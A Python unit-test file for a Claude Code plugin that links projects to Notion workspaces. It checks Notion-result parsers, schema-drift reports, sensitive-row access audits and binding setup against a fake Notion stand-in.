"""Tests of the commands' deterministic part: lib/notionread.py, lib/workspace.py, lib/runs.py and
hooks/command.py, hooks/prompt.py.

The hook scripts run as Claude Code runs them: a separate python3 process, the event's JSON on
stdin. Bindings, session state and repositories live in temporary folders
(``ABRAIN_BINDING_PATH``, ``ABRAIN_STATE_DIR``, ``CLAUDE_PROJECT_DIR``); nothing is written under
the home folder. Notion's results are the stand-in's shapes (``fake_notion_mcp.py``). Standard
library only:

    python3 -m unittest discover -s lib/tests
"""

import copy
import datetime
import json
import os
import re
import shutil
import sys
import tempfile
import time
import unittest
from pathlib import Path

from fixtures import (  # noqa: F401  (fixtures puts lib/ on the path)
    ARCHIVE, current_names_only,
    AGENT_OK, COLLEAGUE, COMPANY, COMPANY_GROUP, EMPLOYEE, OWNER, PACKS, PERSONAL, PROJECT, PROJECT_GROUP, bindings, checks, company_binding,
    memory, new_id, personal_binding, project, sent_input, task,
)
import fake_notion_mcp  # noqa: E402
import hookrun  # noqa: E402
import inbox  # noqa: E402
import notionread  # noqa: E402
import rights  # noqa: E402
import runs  # noqa: E402
import session  # noqa: E402
import workspace  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent.parent
HOOKS = ROOT / "hooks"
WORKSPACE_ID = new_id("9a9a")
PERIMETER = "the Example company workspace: clients, offer, sales, billing and the company brand."


def as_mcp(text):
    return [{"type": "text", "text": text}]


def live_schema(db, ids, pages=None):
    """A live data source shaped like the pack database, in the stand-in's schema format: a
    select's options, a status's groups, a relation's target data source (the stand-in renders
    them as the state of 03-12-2026: ``options``, ``groups``, ``dataSourceUrl``)."""
    schema = {}
    for spec in db["properties"].values():
        if not spec.get("active"):
            continue
        entry = {"name": spec["name"], "type": spec["type"]}
        if spec["type"] in ("select", "multi_select") and spec.get("active_values") is not None:
            entry["options"] = list(spec["active_values"])
        if spec["type"] == "status":
            entry["groups"] = {g: list((spec.get("groups") or {}).get(g) or []) for g in ("to_do", "in_progress", "complete")}
        if spec["type"] == "relation":
            target = ((pages or {}).get(spec["to"]) if spec.get("to_page") else ids.get(spec["to"])) or {}
            entry["target"] = target.get("data_source_id")
            if spec.get("inverse") or spec.get("generated"):
                entry["pair"] = "pAiRiD"  # two-way: the stand-in renders its propertyUrl
        schema[spec["name"]] = entry
    return schema


def seeded(binding):
    """A stand-in workspace state holding a binding's databases, each shaped like its pack."""
    resolved = workspace.resolved_pack(binding["pack"], binding["modules"], PACKS)
    schemas = {}
    for name, entry in binding["databases"].items():
        db = resolved["databases"].get(name)
        if db is not None:
            schemas[entry["data_source_id"]] = {"name": name, "database_id": entry["database_id"],
                                                "schema": live_schema(db, binding["databases"], binding.get("pages")), "views": []}
    return {"schemas": schemas, "rows": {}}


def create_args(note):
    """The notion-create-database call a plan's note names: title, parent page and schema."""
    title = note.split('with title "', 1)[1].split('"', 1)[0]
    parent = note.split("parent page_id ", 1)[1].split(",", 1)[0]
    return {"title": title, "parent": {"type": "page_id", "page_id": parent}, "schema": note.split("and schema:\n", 1)[1].split("\n", 1)[0]}


def settings_for(binding):
    # Only the names the pack gives now: the fixture binding also answers to a renamed database's old name.
    current = workspace.resolved_pack(binding["pack"], binding["modules"], PACKS)["databases"]
    dbs = {n: dict(e, kind="?") for n, e in binding["databases"].items() if n in current}
    return workspace.merge_settings(None, pack=binding["pack"], pack_version="1.0.0", modules=binding["modules"],
                                    perimeter=PERIMETER, workspace_id=WORKSPACE_ID, workspace_name="Example",
                                    owner_user_id=OWNER, company_group_id=binding.get("company_group_id"),
                                    company_group_name="Example internal", databases=dbs,
                                    pages={k: v for k, v in binding["pages"].items() if k != "settings"},
                                    catch_all={"database": "Projects", "row": "General", "page_id": new_id("c9c9")},
                                    **({"parent_page_id": binding["parent_page_id"]} if binding.get("parent_page_id") else {}))


def settings_page(settings, page_id):
    text = ('Here is the result of "fetch" for the Page with URL https://app.notion.com/p/%s:\n<page url="https://app.notion.com/p/%s">\n'
            '<properties>\n{"title": "abrain settings"}\n</properties>\n<content>\n%s\n</content>\n</page>'
            % (page_id, page_id, workspace.settings_markdown(settings)))
    return as_mcp(json.dumps({"metadata": {"type": "page"}, "title": "abrain settings", "text": text}))


class CommandCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        base = Path(self.tmp.name)
        self.binding_dir = base / "bindings"
        self.state_dir = base / "state"
        self.project = base / "project"
        self.project.mkdir()
        self.binding_dir.mkdir()
        self.session_id = "test-session-" + os.urandom(4).hex()
        self.company = current_names_only(company_binding(perimeter=PERIMETER, workspace_id=WORKSPACE_ID, bound_user_name="Example Owner"))

    def tearDown(self):
        self.tmp.cleanup()

    def write_binding(self, binding):
        (self.binding_dir / (binding["connection"] + ".json")).write_text(json.dumps(binding), encoding="utf-8")

    def env(self, **extra):
        env = {k: v for k, v in os.environ.items() if not k.startswith(("CLAUDE", "ABRAIN"))}
        env.update(ABRAIN_BINDING_PATH=str(self.binding_dir), ABRAIN_STATE_DIR=str(self.state_dir),
                   CLAUDE_PROJECT_DIR=str(self.project), CLAUDE_PLUGIN_OPTION_COMPANY_CONNECTION=COMPANY,
                   CLAUDE_PLUGIN_OPTION_PERSONAL_CONNECTION=PERSONAL)
        env.update(extra)
        return env

    def hook(self, script, payload):
        payload = dict(payload)
        payload.setdefault("session_id", self.session_id)
        payload.setdefault("cwd", str(self.project))
        proc = hookrun.run(HOOKS / script, json.dumps(payload), self.env())
        self.assertEqual(proc.returncode, 0, proc.stderr)
        if not proc.stdout.strip():
            return ""
        return json.loads(proc.stdout)["hookSpecificOutput"]["additionalContext"]

    def typed(self, command, args=""):
        return self.hook("command.py", {"hook_event_name": "UserPromptExpansion", "command_name": "abrain:" + command,
                                        "command_args": args, "prompt": "/abrain:%s %s" % (command, args)})

    def tool(self, connection, tool, tool_input, text):
        return self.hook("command.py", {"hook_event_name": "PostToolUse", "tool_name": "mcp__%s__%s" % (connection, tool),
                                        "tool_input": tool_input, "tool_response": as_mcp(text)})

    def stub(self, tool, args):
        """The stand-in's answer, on a workspace that holds the company binding's databases."""
        if not hasattr(self, "notion"):
            self.notion = fake_notion_mcp.Notion(seeded(self.company))
        return self.notion.call(tool, args)

    def git_repo(self, origin):
        (self.project / ".git").mkdir()
        (self.project / ".git" / "config").write_text('[remote "origin"]\n\turl = %s\n' % origin, encoding="utf-8")

    def answer_icons(self, connection, out, sources, pack="company"):
        """Answer the plan's icon calls: the pages' icons, each with
        notion-update-page's ``{"page_id"}``. A database's icon is never asked."""
        for _turn in range(5):
            self.assertNotIn("to see whether its icon held", out)
            if "Next: the icons the pack gives" in out:
                for page, icon in re.findall(r'page_id ([0-9a-f-]{36}), icon "([^"]+)"', out):
                    out = self.tool(connection, "notion-update-page", {"page_id": page, "command": "update_properties", "icon": icon, "allow_async": False},
                                    json.dumps({"page_id": page}))
            else:
                break
        return out

    def answer_view_reads(self, connection, out, sources, pack="company"):
        """Answer the plan's step that fetches each database for its views, with the database
        result's real structure (stand-in): the database's own views, named as the pack names
        them, which the settings page must record, and one of another data source, which it must
        not. ``sources``: database name -> (database id, data source id). Returns the last note
        and the own view ids, by database."""
        self.assertIn("the settings page records its views", out)
        listing = out.split("records its views", 1)[1].split("): ", 1)[1] if "records its views (" in out else out.split("Next, once these views are made", 1)[1]
        resolved = workspace.resolved_pack(pack, workspace.default_modules(pack, PACKS), PACKS)
        names = "|".join(re.escape(n) for n in sorted(resolved["databases"], key=len, reverse=True))  # a name may hold a bracket ("Memory archive (old OS)")
        items = re.findall(r"([0-9a-f]{8}-[0-9a-f-]{27}) \((%s)\)" % names, listing)
        self.assertTrue(items)
        views = {}
        for db_id, name in items:
            db = resolved["databases"][name]
            schema = live_schema(db, {n: {"data_source_id": e[1]} for n, e in sources.items()})
            own = []
            for view in workspace.view_specs(db, resolved):  # each made as the pack's configure says, as the stand-in echoes it
                made = {"id": new_id("7b7b"), "name": view["name"], "type": view["type"]}
                fake_notion_mcp.apply_view_dsl(made, schema, view["dsl"], creating=True)
                own.append(made)
            views[name] = sorted(checks.normalize_id(v["id"]) for v in own)
            text = fake_notion_mcp.database_text(db_id, sources[name][1], name, schema,
                                                 views=own + [{"id": new_id("7b7c"), "data_source_id": new_id("7b7d")}])
            out = self.tool(connection, "notion-fetch", {"id": db_id}, text)
        return out, views


# ---------------------------------------------------------------------------------------------
# Parsers of Notion's results

class TestNotionRead(unittest.TestCase):
    def test_self_groups_and_created_database(self):
        me = notionread.parse_self(as_mcp(json.dumps({"workspace": {"id": WORKSPACE_ID, "name": "Example"},
                                                      "user": {"id": OWNER, "name": "Owner", "type": "person"}})))
        self.assertEqual((me["user_id"], me["workspace_id"], me["user_type"]),
                         (checks.normalize_id(OWNER), checks.normalize_id(WORKSPACE_ID), "person"))
        self.assertIsNone(notionread.parse_self(as_mcp("{}")))
        groups = notionread.parse_groups(as_mcp(json.dumps({"results": [{"id": COMPANY_GROUP, "name": "Example internal"}]})))
        self.assertEqual(groups, [{"id": checks.normalize_id(COMPANY_GROUP), "name": "Example internal"}])
        created = notionread.parse_created_database(as_mcp('<database url="https://app.notion.com/p/%s">\n<data-source url="collection://%s" name="X">'
                                                           % (new_id("1d1d").replace("-", ""), new_id("1e1e"))))
        self.assertTrue(created["database_id"] and created["data_source_id"])
        self.assertNotEqual(created["database_id"], created["data_source_id"])

    def test_schema_of_a_data_source(self):
        resolved = workspace.resolved_pack("company", self_modules(), PACKS)
        ids = company_binding()["databases"]
        db = resolved["databases"][ARCHIVE]
        text = fake_notion_mcp.data_source_text(ids[ARCHIVE]["data_source_id"], ARCHIVE, live_schema(db, ids))
        schema = notionread.parse_schema(as_mcp(text))
        self.assertEqual(schema["data_source_id"], checks.normalize_id(ids[ARCHIVE]["data_source_id"]))
        self.assertEqual(schema["properties"]["Imported type"]["type"], "select")  # packs 3.0.6: the archive's Type, under its present name
        self.assertEqual(schema["properties"]["Imported type"]["options"], ["Decision", "Event", "Fact", "Report"])  # packs 3.0.0: Report rows stay
        self.assertEqual(schema["properties"]["Projects"]["target"], checks.normalize_id(ids["Projects"]["data_source_id"]))
        self.assertIs(schema["properties"]["Projects"]["two_way"], False)  # one-way from Memory: no back side on an entity
        self.assertIs(schema["properties"]["Agent"]["two_way"], False)  # one-way: no propertyUrl
        self.assertIsNone(notionread.parse_schema(as_mcp("no schema here")))

    def test_settings_round_trip_and_rows(self):
        settings = settings_for(company_binding())
        parsed = notionread.parse_settings(settings_page(settings, new_id("5e5e")))
        self.assertEqual(parsed, settings)
        rows, more = notionread.parse_rows(as_mcp(json.dumps({"results": [{"url": "https://app.notion.com/p/%s" % new_id("7a7a").replace("-", ""),
                                                                            "Agent id": AGENT_OK, "Enabled": "__YES__"}], "has_more": True})))
        self.assertEqual(len(rows), 1)
        self.assertTrue(more)
        self.assertEqual(notionread.drive_links(["see https://drive.google.com/file/d/abc/view.", {"u": "https://docs.google.com/document/d/x"}]),
                         ["https://drive.google.com/file/d/abc/view", "https://docs.google.com/document/d/x"])


class TestRealShapes(unittest.TestCase):
    """The readers on the structures the hosted Notion MCP returned on
    02-12-2026, as the stand-in returns them, ids and values
    invented; the bare JSON string a hook received, and the list of content blocks."""

    def setUp(self):
        self.db, self.ds = new_id("d1d1"), new_id("d2d2")
        self.schema = {"Name": {"type": "title"}, "Notes": {"type": "rich_text"}, "Created": {"type": "created_time"}}

    def test_a_data_source_tag_has_double_braces_and_no_name(self):
        """``<data-source url="{{collection://<uuid>}}">``; the id and the title come
        from the ``<data-source-state>`` JSON."""
        text = fake_notion_mcp.data_source_text(self.ds, "Example notes", self.schema, self.db)
        self.assertIn('<data-source url="{{collection://%s}}">' % self.ds, text.replace('\\"', '"'))
        self.assertNotIn(' name="', json.loads(text)["text"].split("<data-source-state>", 1)[0])
        for form in (text, as_mcp(text)):
            schema = notionread.parse_schema(form)
            self.assertEqual(schema["data_source_id"], checks.normalize_id(self.ds))
            self.assertEqual(schema["title"], "Example notes")
            self.assertEqual(schema["properties"]["Notes"]["type"], "rich_text")  # read as "text"
        bare = '<data-source url="{{collection://%s}}">\n</data-source>' % self.ds
        self.assertEqual(notionread._DS_TAG.search(bare).group(1), self.ds)
        created = notionread.parse_created_database(fake_notion_mcp._call("notion-create-database", {"title": "X", "schema": 'CREATE TABLE ("Name" TITLE)'}))
        self.assertTrue(created["database_id"] and created["data_source_id"])
        self.assertNotEqual(created["database_id"], created["data_source_id"])

    def test_a_database_gives_its_views_and_its_trash_state(self):
        own, other, empty = new_id("e1e1"), new_id("e2e2"), new_id("e3e3")
        views = [{"id": own}, {"id": other, "data_source_id": new_id("e4e4")}]
        text = fake_notion_mcp.database_text(self.db, self.ds, "Example notes", self.schema, views, deleted=True)
        found = notionread.parse_database(text)
        self.assertEqual(found["database_id"], checks.normalize_id(self.db))
        self.assertTrue(found["deleted"])
        self.assertEqual(found["data_source_ids"], [checks.normalize_id(self.ds)])
        self.assertEqual([v["view_id"] for v in found["views"]], [checks.normalize_id(own), checks.normalize_id(other)])
        self.assertEqual(notionread.own_view_ids(found, self.ds), [checks.normalize_id(own)])
        self.assertEqual(notionread.parse_schema(text)["data_source_id"], checks.normalize_id(self.ds))  # its schema too
        home = '<database url="{{https://app.notion.com/p/%s}}" inline="false">\n<views>\n<view url="{{view://%s}}">\n{"dataSourceUrl": "", "name": "Mine"}\n</view>\n</views>\n</database>' % (
            self.db.replace("-", ""), empty)
        self.assertEqual(notionread.own_view_ids(notionread.parse_database(home), self.ds), [])  # a view with no data source
        self.assertFalse(notionread.parse_database(fake_notion_mcp.database_text(self.db, self.ds, "X", self.schema))["deleted"])
        page = fake_notion_mcp.row_text(new_id("e5e5"), {"title": "A page", "content": '<database url="{{https://app.notion.com/p/%s}}">' % self.db.replace("-", "")})
        self.assertIsNone(notionread.parse_database(page))  # a child database in a page's content is not the result

    def test_a_page_in_the_trash(self):
        """``<page url="..." deleted>``; a word inside a quoted value is no attribute."""
        page = new_id("e6e6")
        row = {"data_source_id": self.ds, "database": "Example notes", "properties": {"Name": "Trashed thing"}, "deleted": True}
        for form in (fake_notion_mcp.row_text(page, row), as_mcp(fake_notion_mcp.row_text(page, row))):
            self.assertEqual(notionread.page_tag(form), {"page_id": checks.normalize_id(page), "deleted": True})
            fetched = notionread.fetched_row(form)
            self.assertTrue(fetched["deleted"])
            self.assertEqual(fetched["data_source_id"], checks.normalize_id(self.ds))
            self.assertTrue(session.parse_fetch(form)[0][1]["deleted"])
        live = fake_notion_mcp.row_text(page, dict(row, deleted=False))
        self.assertFalse(notionread.fetched_row(live)["deleted"])
        self.assertEqual(notionread.tag_attributes('url="x" title="not deleted here"'), ({"url": "x", "title": "not deleted here"}, []))
        self.assertFalse(notionread.page_tag('<page url="https://app.notion.com/p/%s" title="deleted">' % page.replace("-", ""))["deleted"])

    def test_the_three_query_modes(self):
        rows = {new_id("e7e7"): {"data_source_id": self.ds, "properties": {"Name": 'Kick-off <b><date start="2025-03-04" /></b>'},
                                 "created_time": "2025-03-04T05:06:07.890Z"},
                new_id("e8e8"): {"data_source_id": self.ds, "properties": {"Name": "Follow-up"}, "created_time": "2025-03-05T05:06:07.890Z"}}
        view = new_id("e9e9")
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "rows.json").write_text(json.dumps(rows), encoding="utf-8")
            (Path(tmp) / "schemas.json").write_text(json.dumps({self.ds: {"name": "X", "schema": self.schema, "database_id": self.db,
                                                                          "views": [{"id": view}]}}), encoding="utf-8")
            old = {k: os.environ.get(k) for k in ("FAKE_NOTION_ROWS", "FAKE_NOTION_SCHEMAS")}
            os.environ.update(FAKE_NOTION_ROWS=str(Path(tmp) / "rows.json"), FAKE_NOTION_SCHEMAS=str(Path(tmp) / "schemas.json"))
            try:
                plain = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://" + self.ds}}))
                sql = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {"mode": "sql", "data_source_urls": ["collection://" + self.ds],
                                                                                              "query": 'SELECT * FROM "collection://%s" LIMIT 2' % self.ds}}))
                counted = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {"mode": "sql", "data_source_urls": ["collection://" + self.ds],
                                                                                                  "query": 'SELECT COUNT(*) AS n FROM "collection://%s"' % self.ds}}))
                by_view = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {"mode": "view", "view_url": "view://" + view, "page_size": 1}}))
                by_address = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {"mode": "view", "view_url": "https://www.notion.so/%s?v=%s" % (
                    self.db.replace("-", ""), view.replace("-", ""))}}))
                after = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {
                    "mode": "view", "view_url": "view://" + view, "page_size": 1, "start_cursor": by_view["next_cursor"]}}))
                cut = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://" + self.ds, "limit": 1}}))
                sql_cut = json.loads(fake_notion_mcp._call("notion-query-data-sources", {"data": {
                    "mode": "sql", "data_source_urls": ["collection://" + self.ds], "query": 'SELECT * FROM "collection://%s" LIMIT 1' % self.ds}}))
                with self.assertRaises(ValueError) as told:
                    fake_notion_mcp._call("notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://" + self.ds, "limit": 1,
                                                                                 "start_cursor": by_view["next_cursor"]}})
                refused = str(told.exception)
            finally:
                for key, value in old.items():
                    if value is None:
                        os.environ.pop(key, None)
                    else:
                        os.environ[key] = value
        self.assertEqual(sorted(plain), ["has_more", "results"])
        self.assertEqual(sorted(plain["results"][0]), ["Created", "Name", "Notes", "url"])  # an empty text reads ""
        self.assertEqual(plain["results"][0]["Notes"], "")
        self.assertEqual(sorted(sql), ["data_source_ids", "has_more", "results"])
        self.assertEqual(sorted(sql["results"][0]), ["Created", "Name", "Notes", "createdTime", "id", "url"])
        self.assertIsNone(sql["results"][0]["Notes"])  # SQL: every column, null when empty
        self.assertRegex(sql["results"][0]["url"], r"^https://app\.notion\.com/p/[0-9a-f]{32}$")  # seen on 28-12-2026; without /p/ on 02-12-2026
        self.assertRegex(sql["results"][0]["createdTime"], r"^\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}Z$")
        self.assertEqual(sql["results"][0]["Name"], "Kick-off 2025-03-04")
        self.assertEqual(counted["results"], [{"n": 2}])
        self.assertTrue(by_view["has_more"])
        self.assertIn("next_cursor", by_view)
        self.assertEqual(len(by_address["results"]), 2)
        self.assertNotIn("next_cursor", by_address)
        self.assertEqual(sorted(cut), ["has_more", "results"])  # rows mode: more rows, and no cursor to ask for them (28-12-2026)
        self.assertTrue(cut["has_more"])
        self.assertEqual(sql_cut["has_more"], False)  # under a LIMIT, SQL never says that rows are left
        self.assertEqual([r["url"] for r in by_view["results"] + after["results"]], [r["url"] for r in by_address["results"]])
        self.assertIn("invalid_cursor", refused)
        for result in (plain, sql, by_view):
            parsed, _more = notionread.parse_rows(json.dumps(result))
            self.assertTrue(parsed)
            self.assertTrue(all(set(props) == {"Name", "Notes", "Created"} for _page, props in parsed))  # id, url, createdTime are no properties
        self.assertEqual({p for p, _ in notionread.parse_rows(json.dumps(sql))[0]}, {p for p, _ in notionread.parse_rows(json.dumps(plain))[0]})

    def test_the_shape_check_prints_keys_never_values(self):
        import shape_check
        with tempfile.TemporaryDirectory() as tmp:
            for name in ("fetch-database-row", "fetch-database", "query-sql", "query-view", "search-x"):
                Path(tmp, name + ".hook.json").write_text(json.dumps({"tool_response": shape_check.stand_in(name)}), encoding="utf-8")
            lines, differs = shape_check.compare(tmp)
            self.assertFalse(differs, lines)
            drifted = json.loads(shape_check.stand_in("query-sql"))
            drifted["datasource_ids"] = drifted.pop("data_source_ids")
            drifted["results"][0]["Secret column"] = "a value that must not be printed"
            Path(tmp, "query-sql.hook.json").write_text(json.dumps({"tool_response": [{"type": "text", "text": json.dumps(drifted)}]}),
                                                        encoding="utf-8")
            lines, differs = shape_check.compare(tmp)
        self.assertTrue(differs)
        text = "\n".join(lines)
        self.assertIn("only in the saved result: .datasource_ids[]", text)
        self.assertIn("only in the stand-in's:   .data_source_ids[]", text)
        for value in ("Secret column", "a value that must not be printed", "Example row", "Body."):
            self.assertNotIn(value, text)

    def test_a_background_create_or_update(self):
        """``allow_async`` defaults to true by the tools' description; a task is no page."""
        task = fake_notion_mcp._call("notion-create-pages", {"pages": [{}], "allow_async": True})
        self.assertTrue(notionread.is_async_task({}, task))
        self.assertTrue(notionread.is_async_task({"allow_async": True}, json.dumps({"pages": [{"id": new_id("eaea")}]})))
        self.assertFalse(notionread.is_async_task({"allow_async": False}, fake_notion_mcp._call("notion-create-pages", {"pages": [{}]})))


def self_modules():
    return workspace.default_modules("company", PACKS) + ["import"]


# ---------------------------------------------------------------------------------------------
# The engine

class TestDiffAgainstALiveFixture(unittest.TestCase):
    """/abrain:doctor compares a pack with a fixture of live databases."""

    def setUp(self):
        self.binding = company_binding()
        self.resolved = workspace.resolved_pack("company", self.binding["modules"], PACKS)
        self.ids = self.binding["databases"]

    def test_every_database_matches_its_own_pack(self):
        for name in workspace.build_order(self.resolved):
            db = self.resolved["databases"][name]
            live = {"properties": notionread.parse_schema(as_mcp(fake_notion_mcp.data_source_text(
                self.ids[name]["data_source_id"], name, live_schema(db, self.ids, self.binding["pages"]))))["properties"]}
            self.assertEqual(workspace.diff_database(db, live, self.ids, self.binding["pages"]), [], name)

    def test_drift_is_reported(self):
        db = self.resolved["databases"]["Tasks"]
        schema = live_schema(db, self.ids)
        del schema["Priority"]
        schema["Kind"]["options"] = ["Work", "Follow-up", "Reminder", "Chore"]
        schema["Due"]["type"] = "rich_text"
        schema["Mood"] = {"name": "Mood", "type": "select", "options": []}
        schema["Projects"]["target"] = new_id("bad0")
        live = notionread.parse_schema(as_mcp(fake_notion_mcp.data_source_text(self.ids["Tasks"]["data_source_id"], "Tasks", schema)))["properties"]
        # A relation's direction was never seen in a state: the one-way finding
        # rests on the reader's lenient keys, set here by hand.
        live["Blocked by"]["two_way"] = False
        found = {(f["kind"], f["property"]): f for f in workspace.diff_database(db, {"properties": live}, self.ids)}
        self.assertIn(("missing", "Priority"), found)
        self.assertTrue(found[("missing", "Priority")]["statement"].startswith('ADD COLUMN "Priority" SELECT('))
        self.assertIn(("options-missing", "Kind"), found)
        self.assertIn("'Chore':default", found[("options-missing", "Kind")]["statement"])  # kept, not deleted
        self.assertIn(("options-extra", "Kind"), found)
        self.assertIn(("type", "Due"), found)
        self.assertIn(("undeclared", "Mood"), found)
        self.assertIn(("relation-target", "Projects"), found)
        self.assertIn(("one-way", "Blocked by"), found)

    def test_a_workspace_built_before_the_mark_is_offered_its_property_alone(self):
        """An entity database of an earlier pack gains Written by, and no row's value is touched; a record database, whose
        property is there, gets nothing sent."""
        for name in ("Projects", "Brand Kit"):
            db = self.resolved["databases"][name]
            schema = live_schema(db, self.ids, self.binding["pages"])
            del schema["Written by"]
            live = notionread.parse_schema(as_mcp(fake_notion_mcp.data_source_text(self.ids[name]["data_source_id"], name, schema)))
            found = workspace.diff_database(db, live, self.ids, self.binding["pages"])
            self.assertEqual([(f["kind"], f["property"]) for f in found], [("missing", "Written by")], name)
            self.assertEqual(found[0]["statement"], "ADD COLUMN \"Written by\" SELECT('Person':default, 'Agent':default, 'Import':default)")
            report = runs._check_schema(COMPANY, self.binding, self.resolved, dict(live, data_source_id=checks.normalize_id(self.ids[name]["data_source_id"])))
            self.assertIn("(fix: ADD COLUMN \"Written by\"", report)

    def test_ddl_carries_the_pack(self):
        for pack in ("company", "personal"):
            resolved = workspace.resolved_pack(pack, workspace.default_modules(pack, PACKS), PACKS)
            self.assertEqual(workspace.option_problems(resolved), [])
            ids = {n: {"data_source_id": new_id("d5d5")} for n in workspace.build_order(resolved)}
            for name in workspace.build_order(resolved):
                db = resolved["databases"][name]
                statement = workspace.create_statement(db, [COMPANY, PERSONAL])
                self.assertTrue(statement.startswith('CREATE TABLE ("%s" TITLE' % db["title"]), name)
                self.assertNotIn("RELATION", statement)
                relations, waiting = workspace.relation_statements(db, ids, {})
                expected = [s["name"] for s in db["properties"].values() if s.get("active") and s["type"] == "relation"
                            and not s.get("generated") and not s.get("to_page")]
                self.assertEqual(len([r for r in relations if "RELATION(" in r]), len(expected), name)
        memories = workspace.resolved_pack("company", self_modules(), PACKS)["databases"][ARCHIVE]
        relations, _ = workspace.relation_statements(memories, {n: {"data_source_id": "%032x" % i} for i, n in enumerate(
            workspace.build_order(workspace.resolved_pack("company", self_modules(), PACKS)))}, {})
        self.assertTrue(any("DUAL 'Superseded by' 'superseded_by'" in r for r in relations))  # a self-relation
        self.assertTrue(any(r.startswith('ADD COLUMN "Projects" RELATION(') and "DUAL" not in r for r in relations))  # one-way from Memory

    def test_audit_rows(self):
        binding = dict(self.binding, catch_all={"page_id": PROJECT})
        good = (new_id("a1b1"), memory())
        missing = (new_id("a1b2"), memory(**{"date:Date:start": None}))
        session = (new_id("a1b4"), memory(Type=None))  # a session's row holds none of the import's carried fields, and none is asked
        open_sensitive = (new_id("a1b3"), memory(Sensitive="Health", Access=[COMPANY_GROUP]))
        found = workspace.audit_rows(self.resolved, ARCHIVE, [good, missing, open_sensitive, session], binding)
        self.assertEqual(len(found["required"]), 1)
        self.assertIn("Date", found["required"][0])
        self.assertEqual(len(found["sensitive_open"]), 1)
        self.assertEqual(len(found["catch_all"]), 4)  # every fixture memory links the project used as catch-all here

    def test_audit_rows_takes_any_mark_and_none(self):
        """A person's entity page, marked Person or not marked, misses nothing."""
        rows = [(new_id("aaaa"), project(**{"Written by": mark})) for mark in ("Person", "Agent", None)]
        self.assertEqual(workspace.audit_rows(self.resolved, "Projects", rows, self.binding)["required"], [])

    def test_audit_rows_client_confidence_with_the_project_people(self):
        """A matter the client restricts goes to the project's people,
        marked Client confidence; shared with a project's group it is the expected state, not a
        finding. Open to the company group, it still is; every other mark open to any group too."""
        project_group = "space_permission_group-" + new_id("b1c1")
        rows = [(new_id("a2b1"), memory(Sensitive="Client confidence", Access=[project_group])),
                (new_id("a2b2"), memory(Sensitive="Client confidence", Access=[PROJECT_GROUP])),
                (new_id("a2b3"), memory(Sensitive="Client confidence", Access=[OWNER, COLLEAGUE])),
                (new_id("a2b4"), memory(Sensitive="Client confidence", Access=[COMPANY_GROUP])),
                (new_id("a2b5"), memory(Sensitive="Health", Access=[project_group])),
                (new_id("a2b6"), memory(Sensitive="Money and legal", Access=[PROJECT_GROUP])),
                (new_id("a2b7"), memory(Sensitive="Client confidence", Access=["space_permission_group-" + COMPANY_GROUP]))]
        found = workspace.audit_rows(self.resolved, ARCHIVE, rows, self.binding)["sensitive_open"]
        self.assertEqual(len(found), 4, found)
        self.assertIn(rows[3][0], found[0])
        self.assertIn("company group", found[0])
        # The company group in the form Notion's schema gives a group ("space_permission_group-<UUID>").
        self.assertTrue(any(rows[6][0] in f and "company group" in f for f in found), found)
        self.assertTrue(any(rows[4][0] in f for f in found) and any(rows[5][0] in f for f in found))
        self.assertEqual(PACKS["company"]["levels"]["sensitive"]["project_people"], ["Client confidence"])


class TestAHubThatStillListsItsRows(unittest.TestCase):
    """A personal workspace built before Tasks, Meetings and Sources linked their dossier one-way: /abrain:doctor lists the
    three properties of Dossiers as undeclared and gives no statement (removing them is the admin's act), and once they are
    removed by hand nothing differs."""

    def test_doctor_lists_them_and_removes_nothing(self):
        binding = personal_binding()
        ids = binding["databases"]
        resolved = workspace.resolved_pack("personal", binding["modules"], PACKS)
        schema = lambda name: notionread.parse_schema(as_mcp(fake_notion_mcp.data_source_text(
            ids[name]["data_source_id"], name, live_schema(resolved["databases"][name], ids, binding.get("pages")))))
        dossiers, after = resolved["databases"]["Dossiers"], schema("Dossiers")
        before = copy.deepcopy(after)
        for name in ("Tasks", "Meetings", "Sources"):
            before["properties"][name] = {"type": "relation", "target": checks.normalize_id(ids[name]["data_source_id"]), "two_way": True}
        found = workspace.diff_database(dossiers, before, ids, binding.get("pages"))
        self.assertEqual(sorted((f["kind"], f["property"], f["statement"]) for f in found),
                         [("undeclared", "Meetings", None), ("undeclared", "Sources", None), ("undeclared", "Tasks", None)])
        self.assertEqual(workspace.diff_database(dossiers, after, ids, binding.get("pages")), [])
        for name in ("Tasks", "Meetings", "Sources"):  # the row side, still two-way: nothing to add or change
            live = schema(name)
            live["properties"]["Dossiers"]["two_way"] = True
            self.assertEqual(workspace.diff_database(resolved["databases"][name], live, ids, binding.get("pages")), [], name)


class TestBindingAndGuardAgree(unittest.TestCase):
    def test_composed_binding_loads_and_the_guard_judges_with_it(self):
        settings = settings_for(company_binding())
        me = {"user_id": checks.normalize_id(OWNER), "user_name": "Owner", "workspace_id": checks.normalize_id(WORKSPACE_ID)}
        agents = workspace.agents_from_rows([(new_id("ab01"), {"Agent id": AGENT_OK, "Enabled": "__YES__", "May write": ["Tasks"],
                                                               "Highest level": "internal", "Kind": "Repository agent"})])
        binding = workspace.compose_binding(COMPANY, settings, me, agents, new_id("5e5e"))
        self.assertEqual(workspace.binding_problems(binding, PACKS, me), [])
        self.assertNotIn("marketplace", binding)  # a settings page that names none
        self.assertEqual(workspace.compose_binding(COMPANY, dict(settings, marketplace="team-tools"), me, agents, None)["marketplace"], "team-tools")
        no_group = dict(binding)
        no_group.pop("company_group_id", None)
        note = [p for p in workspace.binding_problems(no_group, PACKS, me) if p.startswith("no company group id")]
        self.assertEqual(note, ["no company group id: the internal level has no group to name, and the guard lets a Sensitive row "
                                "through only with the person writing alone in its Access"])
        with tempfile.TemporaryDirectory() as tmp:
            path = workspace.write_binding(Path(tmp), binding)
            self.assertEqual(oct(path.stat().st_mode & 0o777), "0o600")
            loaded, errors = session.load_bindings(Path(tmp))
        self.assertEqual(errors, {})
